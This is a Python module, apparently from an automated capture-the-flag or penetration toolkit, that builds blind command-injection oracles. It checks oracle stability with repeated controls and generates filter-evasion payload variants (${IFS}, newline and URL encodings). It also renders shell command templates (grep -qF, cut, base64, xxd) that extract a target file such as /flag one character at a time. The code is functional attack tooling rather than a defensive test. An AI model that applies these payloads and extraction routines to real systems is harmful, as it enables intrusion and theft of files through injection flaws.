"""Oracle Lab: generic stability/encoding checks for blind oracles.

No command is executed here. The caller injects a probe callback; this module
only evaluates repeated positive/negative controls and produces safe payload
variants for the worker to validate locally first.

See :mod:`qsight.core.oracle_auto` for the automated workflow built on top of
this module (experiment planning, fallback oracle modes, stability validation
and epoch-bound chunked extraction).
"""
from __future__ import annotations

import base64
import shlex
from dataclasses import dataclass, field
from typing import Any, Awaitable, Callable
from urllib.parse import quote


def _truth(v: Any) -> bool:
    if isinstance(v, dict):
        return bool(v.get("hit", v.get("ok", False)))
    return bool(v)


@dataclass
class OracleExperiment:
    predicate: str
    positive: str
    negative: str
    repeats: int = 3
    oracle_type: str = "http"
    metadata: dict[str, Any] = field(default_factory=dict)


def evaluate_outcomes(positives: list[Any], negatives: list[Any], *, repeats: int = 3) -> dict:
    p = [_truth(x) for x in positives]
    n = [_truth(x) for x in negatives]
    stable = (len(p) >= repeats and all(p) and len(n) >= repeats and not any(n))
    return {
        "stable": stable,
        "positive_ok": sum(p), "positive_total": len(p),
        "negative_ok": len(n) - sum(n), "negative_total": len(n),
        "classification": "stable" if stable else "unstable",
        "reason": "positive/negative controls repeat-consistent" if stable else
                  "oracle unstable: require all positive hits and all negative misses for each repeat",
    }


async def run_oracle(experiment: OracleExperiment,
                     probe: Callable[[str, bool], Awaitable[Any] | Any]) -> dict:
    """Run positives then negatives ``repeats`` times using an injected probe."""
    pos: list[Any] = []
    neg: list[Any] = []
    for _ in range(max(1, experiment.repeats)):
        r = probe(experiment.positive, True)
        if hasattr(r, "__await__"):
            r = await r
        pos.append(r)
        r = probe(experiment.negative, False)
        if hasattr(r, "__await__"):
            r = await r
        neg.append(r)
    out = evaluate_outcomes(pos, neg, repeats=max(1, experiment.repeats))
    out.update({"predicate": experiment.predicate, "oracle_type": experiment.oracle_type,
                "positives": pos, "negatives": neg})
    return out


def batch_allowed(result_or_outcomes: Any) -> bool:
    if isinstance(result_or_outcomes, dict):
        return bool(result_or_outcomes.get("stable"))
    return bool(result_or_outcomes)


def simulate_encoding_variants(payload: str) -> list[dict[str, str]]:
    """Return deterministic encoding candidates for local/source validation."""
    raw = str(payload)
    return [
        {"encoding": "raw", "payload": raw},
        {"encoding": "newline", "payload": raw.replace(" ", "\\n")},
        {"encoding": "ifs", "payload": raw.replace(" ", "${IFS}")},
        {"encoding": "url", "payload": quote(raw, safe="")},
        {"encoding": "newline_url", "payload": quote(raw.replace(" ", "\n"), safe="")},
    ]


DEFAULT_EXTRACTION_CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789{}_-"


def _shell_single(text: str) -> str:
    return "'" + str(text).replace("'", "'\\''") + "'"


def blind_extraction_variants(prefix: str, chars: str = "abcdefghijklmnopqrstuvwxyz0123456789{}_-") -> list[dict[str, Any]]:
    """Describe fixed-prefix strategies; never use unescaped regex for flags."""
    p = str(prefix).replace("'", "'\\''")
    return [
        {"strategy": "grep-fixed", "templated_cmd": f"grep -qF -- '{p}' /flag", "characters": chars},
        {"strategy": "cut-char", "templated_cmd": "cut -c N /flag | grep -qF -- 'C'", "characters": chars},
        {"strategy": "base64-prefix", "templated_cmd": "base64 -w0 /flag | cut -c N | grep -qF -- 'C'", "characters": "A-Za-z0-9+/=", "note": "base64 流逐位提取（原始 prefix 不满足 3 字节对齐时用）；对齐时可直接 grep -qF base64(prefix+candidate)"},
        {"strategy": "hex-prefix", "templated_cmd": "xxd -p /flag | tr -d '\\n' | grep -qF -- 'HEX(prefix+candidate)'", "characters": "0-9a-f"},
    ]


def extraction_specs(prefix: str = "", chars: str | None = None, *,
                     target: str = "/flag", example: str = "a",
                     include_cut: bool = False) -> list[dict[str, Any]]:
    """Auto-generate fixed-prefix / base64 / hex blind-extraction specifications.

    ``prefix`` is the already-known fixed prefix (may be empty).  Each spec maps
    every candidate character to the exact fixed string the oracle should test,
    so callers never have to hand-build regexes or compute base64 alignment:

    * ``fixed-prefix`` -> ``prefix + candidate``
    * ``base64-fixed`` -> base64(prefix + candidate), trailing ``=`` stripped,
      emitted only when ``prefix+candidate`` ends on a 3-byte base64 group
      (``(len(prefix)+1) % 3 == 0``), so it is a real prefix of the encoded
      file.  Otherwise a ``base64-stream`` position spec is generated instead
      (extract the base64 characters one by one, then ``base64 -d``).
    * ``hex-fixed`` -> utf-8 hex of ``prefix + candidate``.
    * ``cut-char`` (only with ``include_cut=True``) -> position-based
      ``cut -c position | grep -qF candidate`` for targets with no usable
      fixed prefix (position starts at 1).

    Every oracle predicate uses ``grep -qF`` (fixed string), never an unescaped
    regular expression.  Nothing here executes a command.
    """
    p = str(prefix or "")
    charset = str(chars or DEFAULT_EXTRACTION_CHARS)
    tgt = shlex.quote(str(target or "/flag"))
    ex = str(example or (charset[0] if charset else "a"))

    raw_matches = {c: p + c for c in charset}
    hex_matches = {c: (p + c).encode("utf-8").hex() for c in charset}
    p_bytes = p.encode("utf-8")
    raw_ex = raw_matches.get(ex, p + ex)
    hex_ex = hex_matches.get(ex, (p + ex).encode("utf-8").hex())
    b64_alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/="
    b64_aligned = ((len(p_bytes) + 1) % 3 == 0)

    specs: list[dict[str, Any]] = [
        {
            "strategy": "fixed-prefix",
            "encoding": "raw",
            "characters": charset,
            "oracle_template": "grep -qF -- '{match}' " + tgt,
            "match_formula": "match = prefix + candidate",
            "candidate_matches": raw_matches,
            "example_match": raw_ex,
            "example_cmd": "grep -qF -- " + _shell_single(raw_ex) + " " + tgt,
            "known_prefix_match": p,
            "known_prefix_safe": True,
            "note": "固定串用 grep -qF；prefix 含单引号时先按 shell 规则转义。",
        },
        (
            {
                "strategy": "base64-fixed",
                "encoding": "base64",
                "characters": charset,
                "oracle_template": "base64 -w0 " + tgt + " | tr -d '\\n' | grep -qF -- '{match}'",
                "match_formula": "match = base64(prefix + candidate).rstrip('=')",
                "candidate_matches": {
                    c: base64.b64encode((p + c).encode("utf-8")).decode("ascii").rstrip("=")
                    for c in charset},
                "example_match": base64.b64encode((p + ex).encode("utf-8")).decode("ascii").rstrip("="),
                "example_cmd": ("base64 -w0 " + tgt + " | tr -d '\\n' | grep -qF -- "
                                + _shell_single(base64.b64encode((p + ex).encode("utf-8")).decode("ascii").rstrip("="))),
                "known_prefix_match": (base64.b64encode(p_bytes).decode("ascii")
                                       if p_bytes and len(p_bytes) % 3 == 0 else ""),
                "known_prefix_safe": bool(p_bytes and len(p_bytes) % 3 == 0),
                "note": "prefix+candidate 正好补齐 3 字节组，所以编码串是完整 base64 输出的前缀；"
                        "若 len(prefix)%3!=2，则自动改用 base64-stream 逐位提取。",
            }
            if b64_aligned else
            {
                "strategy": "base64-stream",
                "encoding": "base64",
                "characters": b64_alphabet,
                "oracle_template": "base64 -w0 " + tgt + " | cut -c {position} | grep -qF -- '{candidate}'",
                "match_formula": "candidate = base64 输出流第 position 个字符（position 从 1 开始）",
                "candidate_matches": {c: c for c in b64_alphabet},
                "example_match": b64_alphabet[0],
                "example_cmd": ("base64 -w0 " + tgt + " | cut -c 1 | grep -qF -- " + _shell_single(b64_alphabet[0])),
                "start_position": 1,
                "known_prefix_match": base64.b64encode(p_bytes[:len(p_bytes) // 3 * 3]).decode("ascii") if p_bytes else "",
                "known_prefix_safe": False,
                "note": "原始前缀长度不满足 (len(prefix)+1)%3==0，不能直接拼 base64 前缀；"
                        "按 position 逐位提取 base64 流（A-Za-z0-9+/=），收集后 base64 -d 还原。",
            }
        ),
        {
            "strategy": "hex-fixed",
            "encoding": "hex",
            "characters": charset,
            "oracle_template": "xxd -p " + tgt + " | tr -d '\\n' | grep -qF -- '{match}'",
            "match_formula": "match = utf8_hex(prefix + candidate)",
            "candidate_matches": hex_matches,
            "example_match": hex_ex,
            "example_cmd": ("xxd -p " + tgt + " | tr -d '\\n' | grep -qF -- "
                            + _shell_single(hex_ex)),
            "known_prefix_match": p_bytes.hex(),
            "known_prefix_safe": True,
            "note": "hex 按字节对齐；xxd -p 后去掉换行再 grep -qF。",
        },
    ]
    if include_cut:
        specs.append(
            {
                "strategy": "cut-char",
                "encoding": "raw",
                "characters": charset,
                "oracle_template": "cut -c {position} " + tgt + " | grep -qF -- '{candidate}'",
                "match_formula": "candidate = 第 position 个字符（position 从 1 开始）",
                "candidate_matches": {c: c for c in charset},
                "example_match": ex,
                "example_cmd": "cut -c 1 " + tgt + " | grep -qF -- " + _shell_single(ex),
                "start_position": 1,
                "known_prefix_match": "",
                "known_prefix_safe": False,
                "note": "未知长度/前缀时逐位 cut；position 从 1 开始，命中候选即该位字符；"
                        "全部候选都不命中通常表示到达末尾。",
            }
        )
    return specs


def render_extraction_specs(prefix: str = "", *, target: str = "/flag",
                            chars: str | None = None, example: str = "a") -> str:
    """Compact human-readable auto-generated fixed-prefix/base64/hex specs."""
    lines: list[str] = []
    for spec in extraction_specs(prefix, chars, target=target, example=example):
        lines.append(f"- {spec['strategy']}: `{spec['example_cmd']}`"
                     f"  （{spec['match_formula']}；候选字符集 {len(spec['characters'])} 个）")
    return "\n".join(lines)


def render_oracle_context(result: dict | None = None, *, max_chars: int = 900) -> str:
    lines = ["## Oracle Lab", "- 任何盲 oracle 必须先跑 positive/negative 对照各 ≥3 次；不稳定不得进入批量提取。"]
    if result:
        lines += [f"- predicate: {result.get('predicate','')}",
                  f"- status: {result.get('classification', 'unknown')} ({result.get('reason','')})"]
    lines += ["- grep 固定前缀用 grep -qF；不要直接拼未转义的 {} 等正则元字符；先本地验证编码。"]
    return "\n".join(lines)[:max_chars]
